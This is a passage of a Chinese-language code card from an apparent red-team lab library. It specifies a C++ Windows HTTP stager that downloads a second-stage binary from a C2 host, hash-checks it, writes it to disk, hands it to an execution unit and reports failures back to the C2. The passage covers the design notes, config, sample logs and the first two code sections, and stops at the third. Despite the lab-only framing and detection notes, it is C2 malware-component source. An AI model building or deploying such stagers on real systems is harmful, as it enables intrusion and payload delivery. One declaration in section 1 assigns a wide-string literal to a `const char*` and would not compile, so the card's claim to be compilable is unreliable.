# HTTP 分阶段 stager（R-C2X-69）
语言/运行时：C++17（MSVC x64，WinHTTP 同步 API + CNG BCrypt） ｜ 平台与架构：Windows 10/11 x64 ｜ 依赖与版本：Windows SDK 10.0.22621（`winhttp.h`、`bcrypt.h`、`winhttp.lib`、`bcrypt.lib`）、MSVC 19.3x（VS 2022 17.x x64 工具集） ｜ 前提与权限：仅已授权隔离靶场；本机回环 `127.0.0.1` 上自建 HTTPS 测试服务与测试 CA（测试 CA 临时导入当前用户 `Root`）；自备测试第二阶段二进制且已知其 SHA-256；普通用户权限，不写注册表、不安装服务、不创建进程 ｜ 动作：`WinHttpOpen → WinHttpConnect → WinHttpOpenRequest(GET, <URI_STAGE2>, ..., WINHTTP_FLAG_SECURE) → WinHttpSetOption 超时 → WinHttpSendRequest → WinHttpReceiveResponse → WinHttpQueryHeaders(WINHTTP_QUERY_STATUS_CODE)` 须 200 且 `Content-Length` 不超 `<MAX_STAGE2_BYTES>` → `WinHttpReadData` 循环读入缓冲、累加长度并滚动 `BCryptOpenAlgorithmProvider(BCRYPT_SHA256_ALGORITHM) → BCryptCreateHash → BCryptHashData → BCryptFinishHash` → 与 `<EXPECTED_SHA256>` 恒定时间比较；长度/哈希不符、404、超时 → 丢弃缓冲重拉 ≤`<MAX_FETCH_RETRIES>` → 通过后写入 `<STAGE2_PATH>` 并只把内存缓冲与长度交给执行单元（本卡不写执行细节）；失败计数 best-effort 上报回 C2 ｜ 占位符：`<C2_HOST>`、`<C2_PORT>`、`<URI_STAGE2>`、`<EXPECTED_SHA256>`、`<MAX_STAGE2_BYTES>`、`<MAX_FETCH_RETRIES>`、`<STAGE2_PATH>`、`<CONFIG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-69 的完整可编译 C++17 单文件实现，源文件保存为 `HTTP分阶段stager.cpp`（UTF-8 无 BOM）。程序在隔离靶场复现「stager 通过 HTTPS 单次 GET 拉取第二阶段二进制、以 `Content-Length` 与流式上限双重限长、用 CNG SHA-256 滚动哈希校验完整性、校验通过后落盘并把内存缓冲与长度交给执行单元」的传输行为，并对照文件创建、进程创建、DNS 与 WinHTTP 遥测做检测观测。

- 只连接本机回环 `127.0.0.1` 或 RFC 1918 私网地址、自建测试服务与测试 CA；配置文件里的 `<EXPECTED_SHA256>` 全零占位值只用于格式演示，运行时必须替换为自备测试第二阶段二进制的 SHA-256，不得写真实域名、公网 IP、私钥、令牌或外部服务地址。
- 只下载自备测试第二阶段二进制：一个由靶场自行编译或生成的无害测试文件（例如仅输出一行文本的测试程序），不提供真实恶意载荷、不下载第三方二进制、不内置常见 C2 stage 特征。
- 本卡实现「下载—校验—落盘—交接」边界，不写执行细节：`handoffToExecutionUnit` 只接收 `std::vector`（元素类型 `uint8_t`）的缓冲与长度并输出交接日志，**不调用** `CreateProcess`、`VirtualAlloc`、`VirtualProtect`、`LoadLibrary` 或任何内存执行 API；「单次 GET 后短时间出现新进程」属于清单行要求的检测观测场景，由靶场编排者另行启动自备测试程序来复现，不由本卡代码触发。
- 配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」；写法与注释按 [写作规范](../../../../../项目文档/写作规范.md)。
- 本卡按清单行只做静态撰写与文档核对，**未编译、未运行、未采集实机事件**，证据状态为 `文档核对`，不写成 `靶场实测`。检测观测与机制参考库内 [C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md) 第 2.4 节与 [网络检测与协议日志检测映射](../../../../检测响应/检测工程与证据/网络检测与协议日志/检测映射.md)，未复制其正文。

### 调用链关键约定与易错点

1. **WinHTTP 句柄层级与 `WINHTTP_FLAG_SECURE`**。`WinHttpOpen` 建会话句柄、`WinHttpConnect(hSession, host, port, 0)` 建连接句柄、`WinHttpOpenRequest(hConnect, L"GET", uri, nullptr, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE)` 建请求句柄；三者都不发起 TCP/TLS 握手，首个 `WinHttpSendRequest` 才触发建连与 Schannel 握手。`WINHTTP_FLAG_SECURE` 要求 TLS 校验服务端证书链与主机名；靶场自签证书须把测试 CA 临时导入 `Cert:\CurrentUser\Root` 且服务端证书 SAN 含 `<C2_HOST>`，本卡**不提供** `SECURITY_FLAG_IGNORE_CERT_*` 忽略校验开关。三个句柄按「请求 → 连接 → 会话」逆序 `WinHttpCloseHandle`，本卡用 `HttpHandle` 守卫保证异常路径也释放。
2. **状态码与 `Content-Length` 的顺序**。`WinHttpReceiveResponse` 返回后先用 `WinHttpQueryHeaders(WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER, ...)` 取状态码，必须等于 `200`；随后在同一请求句柄上取 `WINHTTP_QUERY_CONTENT_LENGTH | WINHTTP_QUERY_FLAG_NUMBER`。若 `Content-Length` 存在且大于 `<MAX_STAGE2_BYTES>`，**立即拒绝**（`E_FRAME`，退出码 3），不进入 `WinHttpReadData` 循环，也不分配大缓冲；若该头缺失（例如 `Transfer-Encoding: chunked`），允许进入读取循环，但仍由流式上限兜底。HTTP 状态非 200（含 404）丢弃缓冲并按重试策略重拉；`413` 视为服务端已拒绝超限，直接退出 3。
3. **超时与错误分类**。每个请求句柄用 `WinHttpSetOption` 设置 `WINHTTP_OPTION_CONNECT_TIMEOUT`、`WINHTTP_OPTION_SEND_TIMEOUT`、`WINHTTP_OPTION_RECEIVE_TIMEOUT`（默认 10000 ms，命令行 `--timeout-ms` 可调）。`ERROR_WINHTTP_TIMEOUT`（12002）归 `E_TIMEOUT`（退出码 2），`ERROR_WINHTTP_SECURE_FAILURE`（12175，含证书不受信、SAN 不匹配）归 `E_VERIFY`（退出码 3），其余连接被拒、DNS 失败与连接重置归 `E_NET`（退出码 2）；`ERROR_WINHTTP_HEADER_NOT_FOUND` 仅表示无 `Content-Length`，不是错误。
4. **滚动哈希与恒定时间比较**。`BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_SHA256_ALGORITHM, nullptr, 0)` → `BCryptCreateHash(hAlg, &hHash, nullptr, 0, nullptr, 0, 0)` → 每读入一块即 `BCryptHashData(hHash, ptr, len, 0)` → `BCryptFinishHash(hHash, digest, 32, 0)`。哈希数据按**实际接收并纳入缓冲的字节**逐块喂入；若某块触发超限截断，只喂入截断前被接受的字节前缀并标记溢出，不把超限部分算进摘要。`<EXPECTED_SHA256>` 先解析为 32 字节，再与 `digest` 用 `ct_equal32` 逐字节累积异或差做恒定时间比较（不提前 `return`），避免按前缀逐字节泄露比较进度。
5. **长度校验的两层含义**。第一层是声明长度与流式上限：`Content-Length`（若存在）必须等于实际接收字节数，且总长度须满足 `1 <= len <= <MAX_STAGE2_BYTES>`；第二层是期望摘要隐含的精确长度：SHA-256 通过后，二进制内容即与自备测试第二阶段文件逐字节一致。任一层不符均丢弃缓冲，记 `stage2.length_mismatch` 或 `stage2.hash_mismatch`，进入重试。超限分支按要求「超限截断」：把缓冲截到 `<MAX_STAGE2_BYTES>` 后停止读取，随后整块清空丢弃，绝不落盘或交接。
6. **重试与缓冲丢弃**。`<MAX_FETCH_RETRIES>` 表示**首次失败后的重拉次数上限**，总尝试次数为 `1 + <MAX_FETCH_RETRIES>`。404、超时、网络中断、长度不符、哈希不符均丢弃缓冲并关闭旧请求句柄、重新完成 `WinHttpOpen`/`WinHttpConnect`/`WinHttpOpenRequest` 全链，按 `200 ms × 已失败次数` 退避（上限 2 s）；`Content-Length` 超限与 `413` 属立即拒绝，不重试。每次失败把失败计数 best-effort POST 到同主机的 `/api/v1/stage2/report`（卡内测试上报端点，非 D04 `/result`），上报失败只记 WARN，不改变主流程退出码。
7. **落盘与交接边界**。哈希通过后先 `CreateFileW(<STAGE2_PATH>, GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr)` 写全量字节并 `FlushFileBuffers`，再调用 `handoffToExecutionUnit(buf, len)`。落盘失败（如 `ERROR_ACCESS_DENIED`）记 `E_PERM`（退出码 4）并**不**交接；交接桩只记录接收长度与摘要前 8 位十六进制，不申请可执行内存、不创建进程、不解释执行缓冲。文件默认不设可执行属性，测试结束按「清理与回滚」删除。
8. **配置注入与自检**。优先级为 `命令行 > CSKF_<NAME> 环境变量 > JSON 字段（--config / CSKF_CONFIG，默认 ./cskf.json）> 编译期默认宏`。默认配置文件不存在跳过文件层；显式 `--config`/`CSKF_CONFIG` 不存在退出 1（`E_ARG`）；JSON 语法错、BOM、非 UTF-8、重复键、顶层非对象、超 1 MiB 退出 3（`E_JSON`）；字段类型不符退出 3（`E_VERIFY`）；范围或格式非法退出 1（`E_ARG`）。`--selftest` 只做四层合并、格式校验与只读输出，不调用 WinHTTP、BCrypt 或写文件。

## 配置、占位符与日志

下表只列本卡用到的占位符；`<URI_STAGE2>`、`<EXPECTED_SHA256>`、`<MAX_STAGE2_BYTES>`、`<MAX_FETCH_RETRIES>`、`<STAGE2_PATH>` 为清单行写法，其余为 D02 通用项。四层注入统一遵循 `命令行 > CSKF_<NAME> > JSON 字段 > CSKF_<NAME>_DEFAULT`。

| 占位符 | 类型与默认值 | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途 |
| --- | --- | --- | --- | --- | --- | --- |
| `<C2_HOST>` | host，`127.0.0.1`；仅 IPv4 回环 `127.0.0.0/8`、RFC 1918 私网或 `.test` 后缀 | `c2_host` | `CSKF_C2_HOST` | `CSKF_C2_HOST_DEFAULT` | `--c2-host` | `WinHttpConnect` 的目标主机与 TLS  SAN 核对对象 |
| `<C2_PORT>` | uint16，`8443`；1–65535 | `c2_port` | `CSKF_C2_PORT` | `CSKF_C2_PORT_DEFAULT` | `--c2-port` | `WinHttpConnect` 的目标端口与日志 `remote_addr` |
| `<URI_STAGE2>` | string，`/api/v1/stage2`；以 `/` 开头，仅 `[A-Za-z0-9._~/-]`，1–256 字符，无连续 `//` | `uri_stage2` | `CSKF_URI_STAGE2` | `CSKF_URI_STAGE2_DEFAULT` | `--uri-stage2` | `WinHttpOpenRequest` 的 GET 对象路径（对应 D02 `<URI>` 的清单行写法） |
| `<EXPECTED_SHA256>` | string，64 位全零占位；须为 64 位小写十六进制 | `expected_sha256` | `CSKF_EXPECTED_SHA256` | `CSKF_EXPECTED_SHA256_DEFAULT` | `--expected-sha256` | 自备测试第二阶段二进制的 SHA-256，与 `BCryptFinishHash` 输出恒定时间比较 |
| `<MAX_STAGE2_BYTES>` | uint32，`1048576`（1 MiB）；1024–4194304（4 MiB 硬上限，对齐 D02 `<MAX_FRAME>`） | `max_stage2_bytes` | `CSKF_MAX_STAGE2_BYTES` | `CSKF_MAX_STAGE2_BYTES_DEFAULT` | `--max-stage2-bytes` | `Content-Length` 预判与 `WinHttpReadData` 循环截断上限 |
| `<MAX_FETCH_RETRIES>` | uint32，`3`；0–10 | `max_fetch_retries` | `CSKF_MAX_FETCH_RETRIES` | `CSKF_MAX_FETCH_RETRIES_DEFAULT` | `--max-fetch-retries` | 首次失败后的重拉次数上限，总尝试次数 `1 + <MAX_FETCH_RETRIES>` |
| `<STAGE2_PATH>` | path，`./out/stage2.bin`；≤260 字符，不含 `..` | `stage2_path` | `CSKF_STAGE2_PATH` | `CSKF_STAGE2_PATH_DEFAULT` | `--stage2-path` | 校验通过后写入自备测试第二阶段二进制的路径 |
| `<CONFIG_FILE>` | path，`./cskf.json`；`--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT` | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置入口，≤1 MiB，UTF-8 无 BOM，顶层须为对象 |
| `<LOG_LEVEL>` | enum，`INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | 日志过滤级别，低于该级别不写 `stderr` |

本卡另有命令行专有选项：`--timeout-ms <ms>`（WinHTTP 连接/发送/接收超时，100–120000，默认 10000）、`--selftest`（只读配置合并与格式校验）、`--help`。测试 CA 的准备路径写作 `./certs/ca.crt`，仅用于靶场临时导入 `Cert:\CurrentUser\Root`，程序不读取私钥、不设置忽略证书错误的选项。

隔离靶场 `cskf.json` 示例（`<EXPECTED_SHA256>` 全零为占位值，必须替换为本机自备测试第二阶段二进制的 SHA-256；不得提交含真实主机的配置）：

```json
{
  "c2_host": "127.0.0.1",
  "c2_port": 8443,
  "uri_stage2": "/api/v1/stage2",
  "expected_sha256": "0000000000000000000000000000000000000000000000000000000000000000",
  "max_stage2_bytes": 1048576,
  "max_fetch_retries": 3,
  "stage2_path": "./out/stage2.bin",
  "log_level": "INFO"
}
```
条件：仅在已授权隔离靶场临时目录使用；全零摘要只用于占位演示，正式拉取必然在哈希比较处失败并耗尽重试，测试后删除配置文件与落盘文件，不提交入库。
检测/噪声：读取配置文件本身不是网络检测对象；落盘 `<STAGE2_PATH>` 在成功分支产生 Sysmon 11（FileCreate），准备配置文件时可能触发文件审计噪声。

`stderr` 日志按 D02 第 4 节输出 JSON Lines（UTF-8 无 BOM，每行一个完整 JSON 对象，≤4 KiB，不写 `null` 占位）：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（固定 `http-stager`）、`event`、`session_id`（stager 阶段尚未注册，恒为空串）、`task_id`（恒为空串）、`rc`（0–4）、`msg`（单行 ≤256 字符）；可选字段 `err`、`remote_addr`、`bytes`、`duration_ms`。事件名：`config.load`、`config.loaded`、`selftest.ok`、`stage2.request.begin`、`http.status`、`stage2.length_rejected`、`stage2.chunk`、`stage2.length_mismatch`、`stage2.hash_mismatch`、`stage2.verified`、`stage2.buffer_discarded`、`retry.backoff`、`stage2.write_ok`、`stage2.handoff`、`report.sent`、`report.failed`、`fetch.exhausted`、`fatal`。日志不打印完整响应体，摘要只取前 8 位十六进制。

一条虚构的失败后重试成功流程日志示例（时间戳、摘要前缀为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-23T08:00:00.101Z","level":"INFO","component":"http-stager","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: host=127.0.0.1 port=8443 uri=/api/v1/stage2 max_bytes=1048576 retries=3"}
{"ts":"2026-12-23T08:00:00.118Z","level":"WARN","component":"http-stager","event":"stage2.hash_mismatch","session_id":"","task_id":"","rc":3,"msg":"SHA-256 mismatch: got=11111111 expected=22222222","err":"E_VERIFY: digest mismatch","remote_addr":"127.0.0.1:8443","bytes":4096}
{"ts":"2026-12-23T08:00:00.121Z","level":"INFO","component":"http-stager","event":"retry.backoff","session_id":"","task_id":"","rc":0,"msg":"discard buffer and refetch: attempt 2/4","remote_addr":"127.0.0.1:8443","bytes":0}
{"ts":"2026-12-23T08:00:00.340Z","level":"INFO","component":"http-stager","event":"stage2.verified","session_id":"","task_id":"","rc":0,"msg":"SHA-256 verified: sha256_prefix=22222222","remote_addr":"127.0.0.1:8443","bytes":4096,"duration_ms":215}
{"ts":"2026-12-23T08:00:00.343Z","level":"INFO","component":"http-stager","event":"stage2.write_ok","session_id":"","task_id":"","rc":0,"msg":"stage2 written to path","bytes":4096}
{"ts":"2026-12-23T08:00:00.344Z","level":"INFO","component":"http-stager","event":"stage2.handoff","session_id":"","task_id":"","rc":0,"msg":"buffer and length handed to execution unit stub (no execution performed)","bytes":4096}
```
条件：仅在已授权隔离靶场运行；`stderr` 由调用方重定向到仅当前用户可读写的受控文件，用完删除，不提交入库；每行可用 `jq -c .` 校验。
检测/噪声：日志是本程序自产记录，不是系统遥测；`stage2.hash_mismatch`、`report.failed` 只表示本地校验或上报失败，不能单独当作恶意活动结论。

| 退出码 | 短码 | 本卡程序返回场景 |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`--selftest` 通过；SHA-256 与长度校验通过后写入 `<STAGE2_PATH>` 并完成内存缓冲交接 |
| 1 | `E_ARG` / `E_NOT_FOUND` | 未知参数或缺值、数值越界、`<C2_HOST>`/`<URI_STAGE2>`/`<EXPECTED_SHA256>`/`<STAGE2_PATH>` 格式非法、显式配置文件不存在；重试耗尽且最后一次失败为 HTTP 404（`E_NOT_FOUND`） |
| 2 | `E_NET` / `E_TIMEOUT` / `E_INTERNAL` | WinHTTP 会话/连接/请求创建或设置超时失败、连接被拒/重置/DNS 失败（`E_NET`）、收发超时 12002（`E_TIMEOUT`）、读取响应头失败、未预期 C++ 异常（`E_INTERNAL`）；重试耗尽按最后一次短码退出 |
| 3 | `E_JSON` / `E_VERIFY` / `E_FRAME` | JSON 语法错、BOM、非 UTF-8、重复键、顶层非对象、超 1 MiB、尾随内容（`E_JSON`）；JSON 字段类型不符、12175 TLS 证书校验失败、SHA-256 不符（`E_VERIFY`）；`Content-Length` 超 `<MAX_STAGE2_BYTES>`、读流超限截断、声明长度与实际不符、HTTP 413（`E_FRAME`） |
| 4 | `E_PERM` | 配置文件读取被拒；创建/写入/刷新 `<STAGE2_PATH>` 被拒 |

构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 /DUNICODE /D_UNICODE HTTP分阶段stager.cpp /link winhttp.lib bcrypt.lib`（MSVC 19.3x，VS 2022 17.x x64 开发者命令提示符；Windows SDK 10.0.22621；输出 `HTTP分阶段stager.exe`，编译产物不提交）。

校验：`HTTP分阶段stager.exe --selftest` 只读校验四层配置、格式与范围并退出 0（不发网络请求、不调用 BCrypt、不写 `<STAGE2_PATH>`），`jq -e . cskf.json >/dev/null` 通过。

## 代码单元

下方按职责分为 12 段；各段按源码顺序排列，每段依次为解析、一个代码块、`条件：` 与 `检测/噪声：` 两行。各代码块首行标注 `HTTP分阶段stager.cpp` 与段序，按序拼合（去掉段标注注释）即为 `构建：` 命令可编译的单文件程序。

### 1. 文件头、编译期默认宏、配置结构与全局状态

本段给出 `HTTP分阶段stager.cpp` 的编译开关、WinHTTP/CNG 头文件与链接库、D02 编译期默认宏、合并后配置 `Cfg`、JSON 字段值结构 `Val`、RAII 句柄守卫 `HttpHandle` 与全局日志阈值。所有默认值仅指向隔离靶场回环，不含真实主机、摘要与凭据。

```cpp
// HTTP分阶段stager.cpp 第 1/12 段：文件头、编译期默认宏、配置结构与全局状态
// HTTP 分阶段 stager（R-C2X-69）—— 仅用于已授权隔离靶场，下载自备测试第二阶段二进制。
// 调用链：WinHttpOpen -> WinHttpConnect -> WinHttpOpenRequest(GET, WINHTTP_FLAG_SECURE)
//        -> WinHttpSendRequest -> WinHttpReceiveResponse -> WinHttpQueryHeaders
//        -> WinHttpReadData 循环 + BCrypt SHA-256 滚动哈希 -> 写盘与内存交接。
// 配置：命令行 > CSKF_* 环境变量 > JSON 文件 > 编译期默认宏（D02 第 3 节）。
// 输出：stderr 上 D02 第 4 节 JSON Lines 日志；退出码 0–4 按 D02 第 5.1 节。
// 边界：不创建进程、不申请可执行内存、不执行缓冲；不做真实 C2 部署。
#define WIN32_LEAN_AND_MEAN
#ifndef NOMINMAX
#define NOMINMAX
#endif
#include <windows.h>
#include <winhttp.h>
#include <bcrypt.h>
#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "bcrypt.lib")
#include <algorithm>
#include <cctype>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <fstream>
#include <map>
#include <set>
#include <string>
#include <utility>
#include <vector>
// D02 第 6.1 节编译期默认宏：仅隔离靶场回环与全零占位摘要，不得写真实资产。
#ifndef CSKF_C2_HOST_DEFAULT
#define CSKF_C2_HOST_DEFAULT "127.0.0.1"
#endif
#ifndef CSKF_C2_PORT_DEFAULT
#define CSKF_C2_PORT_DEFAULT 8443
#endif
#ifndef CSKF_URI_STAGE2_DEFAULT
#define CSKF_URI_STAGE2_DEFAULT "/api/v1/stage2"
#endif
#ifndef CSKF_EXPECTED_SHA256_DEFAULT
#define CSKF_EXPECTED_SHA256_DEFAULT "0000000000000000000000000000000000000000000000000000000000000000"
#endif
#ifndef CSKF_MAX_STAGE2_BYTES_DEFAULT
#define CSKF_MAX_STAGE2_BYTES_DEFAULT 1048576u
#endif
#ifndef CSKF_MAX_FETCH_RETRIES_DEFAULT
#define CSKF_MAX_FETCH_RETRIES_DEFAULT 3u
#endif
#ifndef CSKF_STAGE2_PATH_DEFAULT
#define CSKF_STAGE2_PATH_DEFAULT "./out/stage2.bin"
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif
// 固定上限：读取单块 64 KiB、配置 1 MiB、日志单条 4 KiB、上报请求体 1 KiB。
constexpr DWORD kReadChunk = 65536;
constexpr size_t kMaxCfgBytes = 1048576;
constexpr size_t kMaxLogBytes = 4096;
constexpr const char* kReportPath = "/api/v1/stage2/report";
constexpr const char* kAgent = L"CSKF-Lab-Stager/1.0";
// 合并后的最终配置；cli_* 字段记录对应项是否由命令行显式给出。
struct Cfg {
    std::string host = CSKF_C2_HOST_DEFAULT;                       // 靶场回环或私网主机
    std::string uri = CSKF_URI_STAGE2_DEFAULT;                     // GET 对象路径
    std::string expected = CSKF_EXPECTED_SHA256_DEFAULT;           // 64 位小写十六进制摘要
    std::string stage2_path = CSKF_STAGE2_PATH_DEFAULT;            // 校验通过后的落盘路径
    std::string log_level = CSKF_LOG_LEVEL_DEFAULT;                // 日志过滤级别
    std::string cfg_path = CSKF_CONFIG_DEFAULT;                    // JSON 配置入口路径
    uint16_t port = CSKF_C2_PORT_DEFAULT;                          // 目标端口 1–65535
    uint32_t max_bytes = CSKF_MAX_STAGE2_BYTES_DEFAULT;            // 第二阶段字节上限
    uint32_t retries = CSKF_MAX_FETCH_RETRIES_DEFAULT;             // 首次失败后的重拉次数
    uint32_t timeout_ms = 10000;                                   // WinHTTP 三项超时（毫秒）
    bool cfg_explicit = false;                                     // 配置路径是否显式指定
    bool selftest = false;                                         // 只读自检标记
    bool cli_host = false, cli_port = false, cli_uri = false;      // 命令行覆盖标记
    bool cli_expected = false, cli_max_bytes = false;              // 命令行覆盖标记
    bool cli_retries = false, cli_path = false, cli_level = false; // 命令行覆盖标记
};
// JSON 字段值：str/num/bool 区分 JSON 类型，类型不符按 D02 归 E_VERIFY(3)。
struct Val { std::string s; bool str = false, num = false, boolean = false; };
// 全局日志阈值：配置合并成功后设定，低于该级别的事件不写 stderr。
static int g_log_level = 1;
// HttpHandle：WinHTTP 句柄 RAII 守卫，析构或 reset 时按 WinHTTP 要求关闭句柄。
struct HttpHandle {
    HANDLE h = nullptr;                                            // 会话/连接/请求句柄
    ~HttpHandle() { reset(); }                                     // 异常路径自动释放
    void reset(HANDLE nh = nullptr) {                              // 关闭旧句柄并接管新句柄
        if (h) WinHttpCloseHandle(h);                              // 仅关闭非空句柄
        h = nh;                                                    // 新句柄可为空
    }
    HttpHandle() = default;                                        // 默认构造为空句柄
    HttpHandle(const HttpHandle&) = delete;                        // 禁止拷贝避免双重关闭
    HttpHandle& operator=(const HttpHandle&) = delete;             // 禁止赋值避免悬挂句柄
};
```
条件：见卡头前提；本段另需 MSVC 19.3x x64 与 Windows SDK 10.0.22621，链接 `winhttp.lib` 与 `bcrypt.lib`。
检测/噪声：无独立行为，随主流程（配置合并、WinHTTP 握手与 BCrypt 哈希）触发；本段只有编译期声明与全局阈值，不产生网络或文件事件。

### 2. 错误类型、日志级别、WinHTTP 错误分类与 JSON Lines 输出

本段定义携带 D02 退出码与短码的 `CardError`，实现级别映射、WinHTTP 与 Win32 错误分类、RFC 3339 UTC 时间戳、JSON 字符串转义及 `log_event` 单行输出。`component` 固定为 `http-stager`，`session_id` 与 `task_id` 恒为空串，不新增 D02 以外的日志字段。

```cpp
// HTTP分阶段stager.cpp 第 2/12 段：错误类型、日志级别、WinHTTP 错误分类与 JSON Lines 输出
// CardError：把 D02 退出码(0–4)、错误短码与单行说明从任意深度传到 main 统一记 fatal。
struct CardError {
    int code;                                                      // D02 第 5.1 节退出码分类
    const char* shortCode;                                         // D02 第 5.2 节 E_* 短码
    std::string detail;                                            // 不含令牌、密钥与完整载荷
    bool retryable;                                                // 是否允许丢弃缓冲后重拉
    CardError(int c, const char* s, std::string d, bool retry = true) // 构造并保存四要素
        : code(c), shortCode(s), detail(std::move(d)), retryable(retry) {}
};
// level_of：把 DEBUG/INFO/WARN/ERROR 映射为 0..3 阈值；非法枚举返回 -1 供配置校验拒绝。
static int level_of(const char* s) {
    if (!std::strcmp(s, "DEBUG")) return 0;
    if (!std::strcmp(s, "INFO")) return 1;
    if (!std::strcmp(s, "WARN")) return 2;
    if (!std::strcmp(s, "ERROR")) return 3;
    return -1;
}
// short_for_winhttp：按 WinHTTP 官方错误码把失败归到 D02 短码；12175 为 TLS 校验失败。
static const char* short_for_winhttp(DWORD e) {
    if (e == ERROR_WINHTTP_TIMEOUT) return "E_TIMEOUT";            // 连接/发送/接收超时
    if (e == ERROR_WINHTTP_SECURE_FAILURE) return "E_VERIFY";      // 证书链或主机名校验失败
    return "E_NET";                                                // DNS、拒连、重置等网络错误
}
// exit_of：按 D02 第 5.1 节把短码映射到进程退出码分类 0–4；未知短码按 E_INTERNAL(2) 兜底。
static int exit_of(const char* sc) {
    if (!std::strcmp(sc, "E_OK")) return 0;
    if (!std::strcmp(sc, "E_ARG") || !std::strcmp(sc, "E_NOT_FOUND")) return 1;
    if (!std::strcmp(sc, "E_NET") || !std::strcmp(sc, "E_TIMEOUT") ||
        !std::strcmp(sc, "E_RATE_LIMIT") || !std::strcmp(sc, "E_INTERNAL")) return 2;
    if (!std::strcmp(sc, "E_VERIFY") || !std::strcmp(sc, "E_FRAME") ||
        !std::strcmp(sc, "E_JSON") || !std::strcmp(sc, "E_VERSION") ||
        !std::strcmp(sc, "E_TYPE") || !std::strcmp(sc, "E_FRAG")) return 3;
    if (!std::strcmp(sc, "E_AUTH") || !std::strcmp(sc, "E_PERM")) return 4;
    return 2;
}
// jesc：按 RFC 8259 转义 JSON 字符串中的引号、反斜杠与 C0 控制字符；UTF-8 多字节原样保留。
static std::string jesc(const std::string& s) {
    std::string o;
    for (unsigned char c : s) {
        if (c == '"') o += "\\\"";                                 // 避免破坏字符串边界
        else if (c == '\\') o += "\\\\";                           // 反斜杠自身需转义
        else if (c == '\n') o += "\\n";                            // 保持单行 JSONL
        else if (c == '\r') o += "\\r";
        else if (c == '\t') o += "\\t";
        else if (c < 0x20) { char b[8]; std::snprintf(b, sizeof(b), "\\u%04x", c); o += b; }
        else o += static_cast<char>(c);                            // 可见 ASCII 与 UTF-8 直接追加
    }
    return o;
}
// utc_now：用 GetSystemTime 取 UTC 并格式化为 RFC 3339 毫秒时间戳（末尾固定 Z）。
static std::string utc_now() {
    SYSTEMTIME st{};
    GetSystemTime(&st);
    char b[40];
    std::snprintf(b, sizeof(b), "%04u-%02u-%02uT%02u:%02u:%02u.%03uZ",
                  st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond, st.wMilliseconds);
    return b;
}
// win_err：把 Win32/WinHTTP 错误码格式化为稳定英文文本，不调用 FormatMessage 避免本地化差异。
static std::string win_err(DWORD e) {
    char b[64];
    std::snprintf(b, sizeof(b), "Win32 error %lu", static_cast<unsigned long>(e));
    return b;
}
// to_wide：把仅含 ASCII/UTF-8 的配置字符串转为宽字符供 WinHTTP 与 CreateFileW 使用。
static std::wstring to_wide(const std::string& s) {
    int n = MultiByteToWideChar(CP_UTF8, 0, s.c_str(), -1, nullptr, 0);
    if (n <= 0) throw CardError(1, "E_ARG", "UTF-8 to UTF-16 conversion failed");
    std::wstring w(static_cast<size_t>(n), L'\0');
    MultiByteToWideChar(CP_UTF8, 0, s.c_str(), -1, &w[0], n);
    w.pop_back();                                                  // 去掉转换写入的结尾 NUL
    return w;
}
// log_event：按 D02 第 4 节向 stderr 写一整行 JSON Lines；低于 g_log_level 或超 4 KiB 时截断/丢弃。
// 固定字段 ts/level/component/event/session_id/task_id/rc/msg 必出；可选字段不适用时省略。
static void log_event(const char* lvl, const char* ev, int rc, const std::string& msg,
                      const std::string& err = "", const std::string& remote = "",
                      int bytes = -1, int dur = -1) {
    int lv = level_of(lvl);
    if (lv < 0 || lv < g_log_level) return;                        // 级别过滤
    std::string line = "{\"ts\":\"" + utc_now() + "\",\"level\":\"" + lvl +
        "\",\"component\":\"http-stager\",\"event\":\"" + ev +
        "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
        ",\"msg\":\"" + jesc(msg.substr(0, 256)) + "\"";          // stager 阶段无会话与任务上下文
    if (!err.empty()) line += ",\"err\":\"" + jesc(err.substr(0, 256)) + "\"";
    if (!remote.empty()) line += ",\"remote_addr\":\"" + jesc(remote.substr(0, 128)) + "\"";
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes); // 本次事件实际读写字节数
    if (dur >= 0) line += ",\"duration_ms\":" + std::to_string(dur);
    line += "}\n";
    if (line.size() > kMaxLogBytes) return;                        // 超 4 KiB 不输出，避免半行
    std::fwrite(line.data(), 1, line.size(), stderr);              // 单行原子写入 stderr
    std::fflush(stderr);                                           // 便于靶场实时采集
}
```
条件：见卡头前提；本段需要 Windows UTF-8 代码页转换（`MultiByteToWideChar`）与 `stderr` 可写，日志级别由配置合并阶段设定。
检测/噪声：无独立网络或文件行为；`log_event` 写 `stderr` 属程序自产记录，内容已脱敏，不含摘要全文、私钥与完整响应体。

### 3. 最小 JSON 解析器与 UTF-8/BOM 校验

